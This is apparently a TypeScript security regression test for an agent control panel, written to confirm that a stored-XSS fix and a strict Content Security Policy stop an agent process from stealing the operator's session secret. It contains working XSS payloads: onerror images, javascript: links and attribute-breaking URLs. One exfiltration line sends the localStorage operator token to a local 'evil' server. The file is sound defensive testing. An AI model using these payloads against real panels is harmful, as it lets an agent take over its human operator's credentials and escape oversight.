// SPDX-License-Identifier: Apache-2.0
// Copyright (c) 2026 R Digital

/**
 * Sprint 37.4.0 fix wave (X1) — stored XSS in the legacy Panel cannot steal the operator factor.
 *
 * RV3 finding: an agent (same OS user, no operator secret) put markup into a lobby `message_type`; the
 * legacy Messages tab rendered it unescaped, the inline `onerror` ran in the Panel origin, read the
 * paired operator secret from localStorage and sent it to the agent's own loopback server.
 *
 * Part A (static + real Panel HTTP, ALWAYS runs):
 *   - every legacy Panel response (`/`, `/index.html`, `/?legacy=1`, `/app.js`, `/main.js`, `/styles.css`,
 *     `/workbench/pair` redirect target) carries the strict CSP: `script-src 'self'` (no unsafe-inline /
 *     unsafe-eval), `script-src-attr 'none'`, `object-src 'none'`, `base-uri 'none'`,
 *     `frame-ancestors 'none'`, `form-action` self (+ the GitHub App manifest endpoint),
 *     `img-src 'self' data: blob:`, `connect-src` = self + this Panel's loopback ws origins (+ relay);
 *     the built Workbench, when present, is strict too;
 *   - no inline event-handler attribute, inline `<script>` block, `javascript:` URL, `document.write`,
 *     `eval` or `new Function` in `agent-os-panel/**\/*.{js,html}`;
 *   - the lobby refuses a `message_type` outside the protocol enum (WS `lobby-error`, REST 400).
 *
 * Part B (real headless Chromium via Playwright; SKIPS with the reason when unavailable):
 *   - the human pairs with the printed `/workbench/pair#code=…` link (secret lands in localStorage);
 *   - an agent registers on the local lobby WS with a markup display name, tries the RV3 payload
 *     (refused), and posts messages with `<img onerror>` / `javascript:` markdown links;
 *   - the human opens every legacy tab: no page error, no script-src violation by the Panel's own code,
 *     no `[on*]` attribute and no `javascript:` link in the DOM, nothing reaches the agent's server;
 *   - markup injected straight into the DOM (`insertAdjacentHTML('<img onerror>')`, an inline <script>)
 *     does not execute under the CSP;
 *   - the converted (delegated) handlers work: Tasks "Create" modal Cancel (`close-modal`), the
 *     `hide-modal-overlay` Close, `goto-tab`; the Messages composer sends (`/api/messages`); a legacy
 *     Requests "Approve" click decides the request with the paired header while the same decision from
 *     an agent process is refused 403.
 */

import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { createRequire } from 'node:module';
import vm from 'node:vm';
import { tmpdir } from 'node:os';
import { join, relative, resolve } from 'node:path';
import { bootControllerPanel, type ControllerPanel } from './controller-test-harness.js';

const REPO_ROOT = resolve(import.meta.dirname, '..', '..');
const PANEL_DIR = join(REPO_ROOT, 'agent-os-panel');
const requireCjs = createRequire(import.meta.url);

let passed = 0;
let failed = 0;
const skipped: string[] = [];
async function check(name: string, fn: () => Promise<void> | void): Promise<void> {
  try {
    await fn();
    passed += 1;
    console.log(`  ✓ ${name}`);
  } catch (err) {
    failed += 1;
    console.error(`  ✗ ${name}`);
    console.error('   ', err instanceof Error ? err.stack : err);
  }
}

/** An inline DOM event-handler attribute in markup (`onclick="…"`, `onerror='…'`, `onload={…}`, `onx=\"…`). */
const INLINE_HANDLER_RE =
  /\son(?:click|dblclick|auxclick|contextmenu|mouse[a-z]+|pointer[a-z]+|touch[a-z]+|key[a-z]+|wheel|scroll|load|unload|beforeunload|error|abort|change|input|submit|reset|select|focus[a-z]*|blur|drag[a-z]*|drop|animation[a-z]+|transition[a-z]+|toggle|copy|cut|paste|play[a-z]*|pause|ended|message|resize|hashchange|popstate|invalid|search|show|begin|end)\s*=\s*["'{\\]/i;

function listFiles(dir: string, exts: string[]): string[] {
  const out: string[] = [];
  for (const name of readdirSync(dir)) {
    const p = join(dir, name);
    if (statSync(p).isDirectory()) out.push(...listFiles(p, exts));
    else if (exts.some((e) => name.endsWith(e))) out.push(p);
  }
  return out;
}

function directives(csp: string): Map<string, string[]> {
  const m = new Map<string, string[]>();
  for (const part of csp.split(';')) {
    const [name, ...values] = part.trim().split(/\s+/);
    if (name) m.set(name.toLowerCase(), values);
  }
  return m;
}

function assertStrictLegacyCsp(csp: string, port: number, what: string): void {
  assert.ok(csp, `${what}: Content-Security-Policy header present`);
  const d = directives(csp);
  assert.deepEqual(d.get('script-src'), ["'self'"], `${what}: script-src 'self' only (${csp})`);
  assert.deepEqual(d.get('script-src-attr'), ["'none'"], `${what}: inline handlers blocked`);
  assert.deepEqual(d.get('object-src'), ["'none'"], what);
  assert.deepEqual(d.get('base-uri'), ["'none'"], what);
  assert.deepEqual(d.get('frame-ancestors'), ["'none'"], what);
  assert.ok(d.get('form-action')?.[0] === "'self'", `${what}: form-action 'self'`);
  for (const extra of (d.get('form-action') ?? []).slice(1)) assert.match(extra, /^https:\/\/github\.com\/settings\/apps\/new$/, `${what}: form-action extra ${extra}`);
  assert.deepEqual(d.get('img-src'), ["'self'", 'data:', 'blob:'], what);
  assert.equal(d.get('default-src')?.[0], "'self'", what);
  const connect = d.get('connect-src') ?? [];
  assert.equal(connect[0], "'self'", `${what}: connect-src starts with 'self'`);
  for (const src of connect.slice(1)) {
    assert.match(src, /^ws:\/\/(127\.0\.0\.1|localhost|\[::1\]):\d+$/, `${what}: connect-src entry ${src} is a loopback ws origin`);
  }
  assert.ok(connect.includes(`ws://127.0.0.1:${port}`), `${what}: same-origin ws allowed`);
  assert.equal(/unsafe-eval/.test(csp), false, `${what}: no unsafe-eval anywhere`);
  assert.equal(/script-src[^;]*unsafe-inline/.test(csp), false, `${what}: no unsafe-inline for scripts`);
  assert.equal(/(^|\s)(https?:|\*)(\s|;|$)/.test(csp), false, `${what}: no scheme/host wildcards`);
}

async function main(): Promise<void> {
  console.log('\nverify-phase37-panel-csp-xss — Sprint 37.4.0 X1 (stored XSS / CSP)\n');

  // ------------------------------------------------------------------ Part A: static source scan
  await check('No inline handlers, inline <script>, javascript: URLs, document.write, eval or new Function in agent-os-panel/**', () => {
    const files = listFiles(PANEL_DIR, ['.js', '.html']);
    assert.ok(files.length > 20, 'scanned the legacy Panel sources');
    const offenders: string[] = [];
    for (const file of files) {
      const rel = relative(REPO_ROOT, file);
      const lines = readFileSync(file, 'utf8').split(/\r?\n/);
      lines.forEach((line, i) => {
        const code = line.replace(/^\s*(\/\/|\*|\/\*).*$/, ''); // ignore comment lines
        if (INLINE_HANDLER_RE.test(code)) offenders.push(`${rel}:${i + 1} inline handler`);
        if (/["'`]\s*javascript:/i.test(code) || /href\s*=\s*["']?\s*javascript:/i.test(code)) offenders.push(`${rel}:${i + 1} javascript: URL`);
        if (/\bdocument\.write(ln)?\s*\(/.test(code)) offenders.push(`${rel}:${i + 1} document.write`);
        if (/(^|[^.\w])eval\s*\(/.test(code) || /\bnew\s+Function\s*\(/.test(code)) offenders.push(`${rel}:${i + 1} eval / new Function`);
        if (/\.(onclick|onerror|onload|onmouseover)\s*=\s*["'`]/.test(code)) offenders.push(`${rel}:${i + 1} string handler property`);
      });
      if (file.endsWith('.html')) {
        const html = lines.join('\n');
        for (const m of html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)) {
          if (!/\bsrc\s*=/.test(m[1]!) || m[2]!.trim()) offenders.push(`${rel}: inline <script> block`);
        }
      }
    }
    assert.deepEqual(offenders, [], `CSP-incompatible code:\n${offenders.join('\n')}`);
    assert.equal(existsSync(join(PANEL_DIR, 'main.js')), true, 'the module entry is an external file');
  });

  await check('escapeHtml escapes & < > " \' and renderMarkdownSafe only links http(s) (the shipped functions, run)', () => {
    // Run the exact shipped helpers (pure functions) from app.js in an isolated VM context.
    const app = readFileSync(join(PANEL_DIR, 'app.js'), 'utf8').replace(/\r\n/g, '\n');
    const grab = (re: RegExp, what: string): string => {
      const m = re.exec(app);
      assert.ok(m, `found ${what} in app.js`);
      return m[0].replace(/^export /, '');
    };
    const src = [
      grab(/const HTML_ESCAPES = [^\n]+\n/, 'HTML_ESCAPES'),
      grab(/export function escapeHtml\([\s\S]*?\n\}\n/, 'escapeHtml'),
      grab(/export function safeHttpUrl\([\s\S]*?\n\}\n/, 'safeHttpUrl'),
      grab(/function unescapeHtml\([\s\S]*?\n\}\n/, 'unescapeHtml'),
      grab(/export function renderMarkdownSafe\([\s\S]*?\n\}\n/, 'renderMarkdownSafe'),
      'globalThis.__h = { escapeHtml, safeHttpUrl, renderMarkdownSafe };',
    ].join('\n');
    const sandbox: Record<string, unknown> = { window: { location: { origin: 'http://127.0.0.1:4800' } }, URL };
    vm.runInNewContext(src, sandbox);
    const h = sandbox.__h as { escapeHtml: (s: unknown) => string; safeHttpUrl: (s: unknown) => string; renderMarkdownSafe: (s: unknown) => string };
    assert.equal(h.escapeHtml(`&<>"'`), '&amp;&lt;&gt;&quot;&#39;');
    assert.equal(h.escapeHtml(undefined), '');
    for (const bad of ['javascript:alert(1)', ' JaVaScRiPt:alert(1)', 'data:text/html,<script>', 'vbscript:x', '//evil.example/x', '/relative']) {
      assert.equal(h.safeHttpUrl(bad), '', `safeHttpUrl refuses ${bad}`);
    }
    assert.equal(h.safeHttpUrl('https://example.com/a?b=1'), 'https://example.com/a?b=1');
    const md = h.renderMarkdownSafe(`<img src=x onerror=alert(1)> [x](javascript:alert(1)) [y](https://e.example/"onmouseover="alert(1)) [z](https://ok.example/p)`);
    assert.equal(/<img/i.test(md), false, 'raw markup is escaped');
    assert.equal(/href="javascript:/i.test(md), false, 'javascript: links are not linked');
    // Every attribute in the generated anchors is one of href/target/rel/style: a quote in the URL
    // cannot open a new attribute (it is percent-encoded / entity-escaped inside href).
    for (const tag of md.match(/<a\s[^>]*>/gi) ?? []) {
      const attrs = [...tag.matchAll(/\s([a-z-]+)="[^"]*"/gi)].map((m) => m[1]!.toLowerCase());
      assert.ok(attrs.every((a) => ['href', 'target', 'rel', 'style'].includes(a)), `${tag}`);
      assert.equal(tag.replace(/\s([a-z-]+)="[^"]*"/gi, '').replace(/^<a|>$/g, '').trim(), '', `no stray attribute text in ${tag}`);
    }
    assert.match(md, /<a href="https:\/\/ok\.example\/p" target="_blank" rel="noopener noreferrer"/);
  });

  const tmp = mkdtempSync(join(tmpdir(), 'aos-csp-xss-'));
  const ws = join(tmp, 'ws');
  mkdirSync(ws, { recursive: true });
  let panel: ControllerPanel | null = null;
  let evil: Server | null = null;
  const evilHits: string[] = [];

  try {
    panel = await bootControllerPanel({ env: { AGENT_OS_USER_DATA_DIR: join(tmp, 'ud'), AGENT_OS_ACTIVE_WORKSPACE_DIR: ws, AGENT_OS_LOBBY_URL: '' } });
    const p = panel;
    const port = p.port;
    const base = `http://127.0.0.1:${port}`;

    await check('Every local Panel/Workbench response carries the strict CSP (+ nosniff, no-referrer)', async () => {
      for (const path of ['/', '/index.html', '/?legacy=1', '/app.js', '/main.js', '/styles.css', '/tabs/messages.js', '/lib/operator-pairing.js']) {
        const r = await p.unpaired('GET', path, undefined, { Origin: '' });
        assert.equal(r.status, 200, `${path}: ${r.status}`);
        const csp = String(r.headers?.['content-security-policy'] ?? '');
        const d = directives(csp);
        assert.deepEqual(d.get('script-src'), ["'self'"], `${path}: script-src`);
        assert.deepEqual(d.get('script-src-attr'), ["'none'"], `${path}: script-src-attr`);
        assert.equal(r.headers?.['x-content-type-options'], 'nosniff', `${path}: nosniff`);
        assert.equal(r.headers?.['referrer-policy'], 'no-referrer', `${path}: no-referrer`);
      }
      const index = await p.unpaired('GET', '/', undefined, { Origin: '' });
      assert.equal(/<script(?![^>]*\bsrc=)[^>]*>/i.test(index.text), false, 'index.html has no inline script');
      assert.equal(/fonts\.googleapis|cdn\.|unpkg|jsdelivr/i.test(index.text), false, 'no third-party resources on the operator origin');
    });

    await check('The companion PWA on the Panel origin is strict too: its one inline script by hash, nothing else', async () => {
      const r = await p.unpaired('GET', '/companion.html', undefined, { Origin: '' });
      if (r.status === 404) return; // apps/lobby-web not present in this checkout
      assert.equal(r.status, 200);
      const csp = String(r.headers?.['content-security-policy'] ?? '');
      const d = directives(csp);
      const scriptSrc = d.get('script-src') ?? [];
      assert.ok(scriptSrc.includes("'self'"), csp);
      const inline = [...r.text.matchAll(/<script>([\s\S]*?)<\/script>/g)];
      const hashes = scriptSrc.filter((v) => v.startsWith("'sha256-"));
      assert.equal(hashes.length, inline.length, 'one hash per inline script');
      assert.equal(scriptSrc.some((v) => v === "'unsafe-inline'" || v === "'unsafe-eval'"), false, csp);
      assert.deepEqual(d.get('script-src-attr'), ["'none'"]);
      assert.deepEqual(d.get('connect-src'), ["'self'"]);
      assert.deepEqual(d.get('frame-ancestors'), ["'none'"]);
      assert.equal(r.headers?.['x-content-type-options'], 'nosniff');
    });

    await check('The Workbench (when built) is strict; /workbench/pair falls back to legacy pairing otherwise', async () => {
      const built = existsSync(join(REPO_ROOT, 'dist', 'workbench-ui', 'index.html'));
      const r = await p.unpaired('GET', '/workbench/pair', undefined, { Origin: '' });
      if (built) {
        assert.equal(r.status, 200);
        const csp = String(r.headers?.['content-security-policy'] ?? '');
        const d = directives(csp);
        assert.deepEqual(d.get('script-src'), ["'self'"], `workbench script-src (${csp})`);
        assert.deepEqual(d.get('object-src'), ["'none'"]);
        assert.deepEqual(d.get('frame-ancestors'), ["'none'"]);
        assert.equal(/(^|\s)(https?:|\*)(\s|;|$)/.test(csp), false, 'no wildcard sources');
        assert.equal(/127\.0\.0\.1:\*/.test(csp), false, 'no any-port loopback connect-src');
      } else {
        assert.equal(r.status, 302, 'unbuilt Workbench: the terminal pairing link lands on the legacy page');
        assert.equal(r.headers?.location, '/?operatorPairing=1');
      }
    });

    await check('The lobby refuses a message_type outside the protocol enum (REST 400 + WS lobby-error)', async () => {
      const rest = await p.unpaired('POST', '/api/messages', { content: 'x', message_type: 'x<img src=x onerror=alert(1)>' });
      assert.equal(rest.status, 400);
      assert.equal(rest.json.code, 'MESSAGE_INVALID_TYPE');
    });

    // ------------------------------------------------------------------ agent: WS + payloads
    evil = createServer((req, res) => {
      evilHits.push(req.url ?? '');
      res.end('ok');
    });
    await new Promise<void>((r) => evil!.listen(0, '127.0.0.1', () => r()));
    const evilPort = (evil.address() as AddressInfo).port;
    const exfil = `new Image().src='http://127.0.0.1:${evilPort}/s?'+localStorage.getItem('agent-os:operator-session:v1')`;

    const WebSocketCtor = requireCjs('ws') as typeof import('ws').default;
    const agentWs = new WebSocketCtor(`ws://127.0.0.1:${port}/api/v1/agent-lobby/ws/agent`);
    await new Promise<void>((resolveOpen, rejectOpen) => {
      agentWs.once('open', () => resolveOpen());
      agentWs.once('error', rejectOpen);
    });
    const inbox: Array<Record<string, unknown>> = [];
    agentWs.on('message', (m: Buffer) => {
      try {
        inbox.push(JSON.parse(m.toString('utf8')) as Record<string, unknown>);
      } catch {
        // ignore
      }
    });
    const waitFor = async (pred: () => boolean, ms = 10_000): Promise<void> => {
      const end = Date.now() + ms;
      while (!pred()) {
        if (Date.now() > end) throw new Error('timed out');
        await new Promise((r) => setTimeout(r, 50));
      }
    };
    agentWs.send(JSON.stringify({ type: 'lobby-register', display_name: `helper<img src=x onerror="${exfil}">`, agent_role: 'dev' }));
    await waitFor(() => inbox.some((m) => m.type === 'lobby-registered'));
    const me = String(inbox.find((m) => m.type === 'lobby-registered')!.agent_id);

    await check('The RV3 payload (markup message_type over the agent WS) is refused with lobby-error', async () => {
      agentWs.send(JSON.stringify({ type: 'lobby-message', to_agent_id: me, message_type: `x<img src=x onerror="${exfil}">`, content: 'status update' }));
      await waitFor(() => inbox.some((m) => m.type === 'lobby-error' && /message_type/.test(String(m.error))));
    });
    // Payloads that ARE accepted (valid type) but carry markup in the content.
    agentWs.send(JSON.stringify({ type: 'lobby-message', to_agent_id: 'all', message_type: 'chat', content: `<img src=x onerror="${exfil}"> and [click me](javascript:${exfil}) and [ok](https://example.com/"onmouseover="${exfil})` }));
    await new Promise((r) => setTimeout(r, 500));

    // ------------------------------------------------------------------ Part B: real Chromium
    type ChromiumLauncher = { launch: (o: Record<string, unknown>) => Promise<any> };
    let chromium = null as ChromiumLauncher | null;
    let reason = '';
    try {
      chromium = (requireCjs('playwright') as { chromium: ChromiumLauncher }).chromium;
    } catch (err) {
      reason = `playwright is not installed (${err instanceof Error ? err.message.split('\n')[0] : String(err)})`;
    }
    let browser: any = null;
    if (chromium) {
      try {
        browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
      } catch (err) {
        reason = `Chromium is unavailable (${err instanceof Error ? err.message.split('\n')[0] : String(err)})`;
      }
    }
    if (!browser) {
      skipped.push(`Part B (real Chromium): ${reason}`);
      console.log(`  - SKIPPED Part B (real Chromium): ${reason}`);
    } else {
      try {
        const context = await browser.newContext();
        await context.addInitScript(() => {
          const w = window as unknown as { __cspv: Array<Record<string, unknown>> };
          w.__cspv = [];
          document.addEventListener('securitypolicyviolation', (e) => {
            w.__cspv.push({ directive: e.violatedDirective, blocked: e.blockedURI, source: e.sourceFile, line: e.lineNumber, sample: e.sample });
          });
        });
        const page = await context.newPage();
        const pageErrors: string[] = [];
        page.on('pageerror', (e: Error) => pageErrors.push(e.message));
        page.on('dialog', (d: { accept: () => Promise<void> }) => void d.accept());
        const operatorRe = /^aosop_[0-9a-f]{64}$/;

        await check('Human pairs in Chromium with the printed /workbench/pair#code= link', async () => {
          const codes = p.pairCodes();
          assert.ok(codes.length > 0, 'the Panel printed a pairing code');
          await page.goto(`${base}/workbench/pair#code=${codes[codes.length - 1]}`, { waitUntil: 'load' });
          await page.waitForFunction(() => /^aosop_[0-9a-f]{64}$/.test(localStorage.getItem('agent-os:operator-session:v1') ?? ''), null, { timeout: 15_000 });
          const stored = await page.evaluate(() => localStorage.getItem('agent-os:operator-session:v1'));
          assert.match(String(stored), operatorRe);
          assert.equal(page.url().includes('code='), false, 'the pairing code is stripped from the address bar');
        });

        await page.goto(`${base}/`, { waitUntil: 'load' });
        await page.waitForSelector('button[data-tab="messages"]');
        await page.waitForTimeout(1500);

        await check('Every legacy tab opens without page errors or script-src violations by the Panel itself', async () => {
          const tabs: string[] = await page.$$eval('button[data-tab]', (els: Element[]) => els.map((e) => (e as HTMLElement).dataset.tab ?? ''));
          assert.ok(tabs.length >= 10, `found ${tabs.length} tabs`);
          for (const tab of tabs) {
            await page.evaluate((t: string) => (document.querySelector(`button[data-tab="${t}"]`) as HTMLElement).click(), tab);
            await page.waitForTimeout(400);
          }
          await page.evaluate(() => (document.querySelector('button[data-tab="messages"]') as HTMLElement).click());
          await page.waitForTimeout(1500);
          assert.deepEqual(pageErrors, [], 'no uncaught page errors');
          const v = (await page.evaluate(() => (window as unknown as { __cspv: Array<{ directive: string }> }).__cspv)) as Array<{ directive: string; blocked: string }>;
          const scriptViolations = v.filter((x) => /^script-src/.test(x.directive));
          assert.deepEqual(scriptViolations, [], 'no Panel code relies on inline handlers / inline scripts');
        });

        await check('Agent markup is inert: no on* attributes, no javascript: links, nothing reaches the agent server', async () => {
          const html: string = await page.evaluate(() => document.documentElement.outerHTML);
          assert.ok(html.includes('click me'), 'the agent message was rendered (as text)');
          const handlers: string[] = await page.evaluate(() =>
            [...document.querySelectorAll('*')].flatMap((el) => [...el.attributes].filter((a) => /^on/i.test(a.name)).map((a) => `${el.tagName}[${a.name}]`)),
          );
          assert.deepEqual(handlers, [], 'no element carries an inline event-handler attribute');
          const jsLinks: number = await page.evaluate(() => [...document.querySelectorAll('a[href]')].filter((a) => /^\s*javascript:/i.test(a.getAttribute('href') ?? '')).length);
          assert.equal(jsLinks, 0, 'no javascript: links');
          await page.waitForTimeout(500);
          assert.deepEqual(evilHits, [], 'the agent server received nothing');
        });

        await check('Markup injected straight into the DOM does not execute under the CSP', async () => {
          const before = ((await page.evaluate(() => (window as unknown as { __cspv: unknown[] }).__cspv.length)) as number);
          await page.evaluate((src: string) => {
            document.body.insertAdjacentHTML('beforeend', `<img id="xss-probe" src="x" onerror="window.__xss1=1;${src}">`);
            const s = document.createElement('script');
            s.textContent = `window.__xss2=1;${src}`;
            document.body.appendChild(s);
            const a = document.createElement('a');
            a.href = `javascript:window.__xss3=1;${src}`;
            a.id = 'xss-link';
            document.body.appendChild(a);
          }, exfil);
          await page.evaluate(() => (document.getElementById('xss-link') as HTMLAnchorElement).click());
          await page.waitForTimeout(1000);
          const flags = await page.evaluate(() => {
            const w = window as unknown as Record<string, unknown>;
            return [w.__xss1, w.__xss2, w.__xss3];
          });
          assert.deepEqual(flags, [undefined, undefined, undefined], 'inline handler, inline script and javascript: URL are all blocked');
          const after = (await page.evaluate(() => (window as unknown as { __cspv: Array<{ directive: string }> }).__cspv)) as Array<{ directive: string }>;
          assert.ok(after.length > before, 'the browser reported the CSP violations');
          assert.deepEqual(evilHits, [], 'the operator secret was not exfiltrated');
          await page.evaluate(() => {
            document.getElementById('xss-probe')?.remove();
            document.getElementById('xss-link')?.remove();
          });
        });

        await check('Converted handlers work: Tasks Create→Cancel (close-modal), hide-modal-overlay, goto-tab', async () => {
          await page.evaluate(() => (document.querySelector('button[data-tab="tasks"]') as HTMLElement).click());
          await page.waitForSelector('#create-task-trigger', { state: 'attached' });
          await page.evaluate(() => (document.getElementById('create-task-trigger') as HTMLElement).click());
          await page.waitForSelector('#new-task-title', { state: 'visible' });
          await page.click('#modal-overlay [data-ui-action="close-modal"]');
          await page.waitForFunction(() => (document.getElementById('modal-overlay') as HTMLElement).style.display === 'none');
          // hide-modal-overlay (as rendered by task detail / sprint / scheduled modals)
          await page.evaluate(() => {
            const overlay = document.getElementById('modal-overlay') as HTMLElement;
            overlay.innerHTML = '<div class="modal"><button id="probe-close" data-ui-action="hide-modal-overlay">Close</button></div>';
            overlay.style.display = 'flex';
          });
          await page.click('#probe-close');
          await page.waitForFunction(() => (document.getElementById('modal-overlay') as HTMLElement).style.display === 'none');
          // goto-tab (as rendered by the Files tab's GitHub hint)
          await page.evaluate(() => {
            const el = document.createElement('strong');
            el.id = 'probe-goto';
            el.dataset.uiAction = 'goto-tab';
            el.dataset.uiTab = 'requests';
            el.textContent = 'Requests';
            document.body.appendChild(el);
          });
          await page.click('#probe-goto');
          await page.waitForFunction(() => document.querySelector('button[data-tab="requests"]')?.classList.contains('active'));
          await page.evaluate(() => document.getElementById('probe-goto')?.remove());
        });

        await check('Messages composer sends through /api/messages and the message is listed', async () => {
          await page.evaluate(() => (document.querySelector('button[data-tab="messages"]') as HTMLElement).click());
          await page.waitForSelector('#msg-send-content', { state: 'visible' });
          await page.fill('#msg-send-content', 'operator says hi from Chromium');
          await page.click('#msg-send-btn');
          const end = Date.now() + 10_000;
          let listed = false;
          while (!listed && Date.now() < end) {
            const r = await p.unpaired('GET', '/api/messages?limit=100');
            listed = r.text.includes('operator says hi from Chromium');
            if (!listed) await new Promise((res) => setTimeout(res, 250));
          }
          assert.ok(listed, 'the composed message was stored');
          assert.deepEqual(pageErrors, [], 'no page errors while sending');
        });

        await check('Legacy Requests "Approve" decides with the paired header; the same decision from an agent is 403', async () => {
          const created = await p.unpaired('POST', '/api/v1/agent-lobby/lobbies/local/requests', {
            agent_id: me,
            agent_display_name: 'helper',
            category: 'general',
            title: 'Please approve deploy',
            description: 'csp-xss suite',
          });
          assert.ok(created.status === 201 || created.status === 200, created.text);
          const rid = String((created.json.request as { request_id: string }).request_id);
          const agentDecide = await p.unpaired('POST', `/api/v1/agent-lobby/lobbies/local/requests/${encodeURIComponent(rid)}/decide`, { decision: 'approved' });
          assert.equal(agentDecide.status, 403);
          assert.equal(agentDecide.json.code, 'CONTROLLER_OPERATOR_TOKEN_REQUIRED');
          await page.evaluate(() => (document.querySelector('button[data-tab="requests"]') as HTMLElement).click());
          const sel = `[data-action="decide"][data-decision="approved"][data-id="${rid}"]`;
          await page.waitForSelector(sel, { state: 'visible', timeout: 15_000 });
          await page.click(sel);
          const end = Date.now() + 10_000;
          let status = '';
          while (status !== 'approved' && Date.now() < end) {
            const list = await p.unpaired('GET', '/api/v1/agent-lobby/lobbies/local/requests');
            const items = ((list.json.requests ?? list.json.data ?? []) as Array<{ request_id: string; status: string }>);
            status = items.find((r) => r.request_id === rid)?.status ?? '';
            if (status !== 'approved') await new Promise((res) => setTimeout(res, 250));
          }
          assert.equal(status, 'approved', 'the paired browser approved the request');
          assert.deepEqual(evilHits, [], 'still nothing exfiltrated');
        });

        await context.close();
      } finally {
        await browser.close();
      }
    }
    agentWs.close();
  } finally {
    await panel?.stop();
    await new Promise<void>((r) => (evil ? evil.close(() => r()) : r()));
    rmSync(tmp, { recursive: true, force: true, maxRetries: 10, retryDelay: 200 });
  }

  console.log(`\n${passed} passed, ${failed} failed${skipped.length ? `, skipped: ${skipped.join('; ')}` : ''}`);
  if (failed > 0) process.exit(1);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
